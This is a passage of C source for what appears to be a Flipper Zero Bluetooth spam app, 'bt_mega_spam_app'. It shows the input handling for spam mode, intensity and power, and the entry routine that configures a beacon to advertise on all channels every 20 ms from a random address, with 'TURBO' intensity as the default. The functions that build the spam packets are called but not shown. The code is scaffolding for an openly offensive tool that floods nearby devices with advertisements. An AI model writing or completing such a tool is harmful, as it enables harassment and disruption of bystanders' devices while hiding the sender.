        case InputKeyRight:
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
            need_restart = true;
            break;
        case InputKeyUp:
            app->intensity = (app->intensity + 1) % INTENSITY_COUNT;
            need_restart = true;
            break;
        case InputKeyDown:
            app->intensity = (app->intensity + INTENSITY_COUNT - 1) % INTENSITY_COUNT;
            need_restart = true;
            break;
        case InputKeyBack:
            app->exiting = true;
            furi_mutex_release(app->mutex);
            return;
        default:
            changed = false;
            break;
        }
        break;

    case InputTypeLong:
        if(event->key == InputKeyUp) {
            app->power = (app->power + 1) % POWER_COUNT;
            need_restart = true;
        } else if(event->key == InputKeyDown) {
            app->power = (app->power + POWER_COUNT - 1) % POWER_COUNT;
            need_restart = true;
        } else {
            changed = false;
        }
        break;

    case InputTypeRepeat:
        if(event->key == InputKeyLeft) {
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
            need_restart = true;
        } else if(event->key == InputKeyRight) {
            app->mode = (app->mode + 1) % SPAM_MODE_COUNT;
            need_restart = true;
        } else {
            changed = false;
        }
        break;

    default:
        changed = false;
        break;
    }

    need_restart = need_restart && app->running;
    furi_mutex_release(app->mutex);

    if(need_restart) restart_spam(app);
    if(changed) view_port_update(app->view_port);
}

static void anim_timer_callback(void* ctx) {
    SpamApp* app = ctx;
    app->phase = (app->phase + 1) % 60;
    view_port_update(app->view_port);
}

/* ---------- entry ---------- */

int32_t bt_mega_spam_app(void* p) {
    UNUSED(p);

    /* Save previous beacon state */
    GapExtraBeaconConfig prev_cfg;
    const GapExtraBeaconConfig* prev_ptr = furi_hal_bt_extra_beacon_get_config();
    if(prev_ptr) memcpy(&prev_cfg, prev_ptr, sizeof(prev_cfg));
    uint8_t prev_data[EXTRA_BEACON_MAX_DATA_SIZE];
    uint8_t prev_len = furi_hal_bt_extra_beacon_get_data(prev_data);
    bool    prev_active = furi_hal_bt_extra_beacon_is_active();
    if(prev_active) furi_hal_bt_extra_beacon_stop();

    SpamApp* app = malloc(sizeof(SpamApp));
    memset(app, 0, sizeof(SpamApp));
    app->mutex = furi_mutex_alloc(FuriMutexTypeNormal);

    app->radio_ok = furi_hal_bt_is_alive();

    app->base_config.adv_channel_map    = GapAdvChannelMapAll;
    app->base_config.adv_power_level   = GapAdvPowerLevel_6dBm;
    app->base_config.address_type      = GapAddressTypeRandom;
    app->base_config.min_adv_interval_ms = 20;
    app->base_config.max_adv_interval_ms = 20;
    make_random_address(app->base_config.address);

    app->power     = 0;
    app->intensity = 3; /* TURBO by default */
    app->mode      = 1;

    app->notification = furi_record_open(RECORD_NOTIFICATION);

    app->view_port = view_port_alloc();
    view_port_draw_callback_set(app->view_port, draw_callback, app);
    view_port_input_callback_set(app->view_port, input_callback, app);

    app->gui = furi_record_open(RECORD_GUI);
    gui_add_view_port(app->gui, app->view_port, GuiLayerFullscreen);

    app->anim_timer = furi_timer_alloc(anim_timer_callback, FuriTimerTypePeriodic, app);
    furi_timer_start(app->anim_timer, 100);

    while(!app->exiting) {
        furi_delay_ms(100);
    }

    furi_timer_stop(app->anim_timer);
    furi_timer_free(app->anim_timer);

    stop_spam(app);

    gui_remove_view_port(app->gui, app->view_port);
    view_port_free(app->view_port);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);

    if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
    if(prev_ptr) furi_hal_bt_extra_beacon_set_config(&prev_cfg);
    furi_hal_bt_extra_beacon_set_data(prev_data, prev_len);
    if(prev_active) furi_hal_bt_extra_beacon_start();

    furi_mutex_free(app->mutex);
    free(app);
    return 0;
}
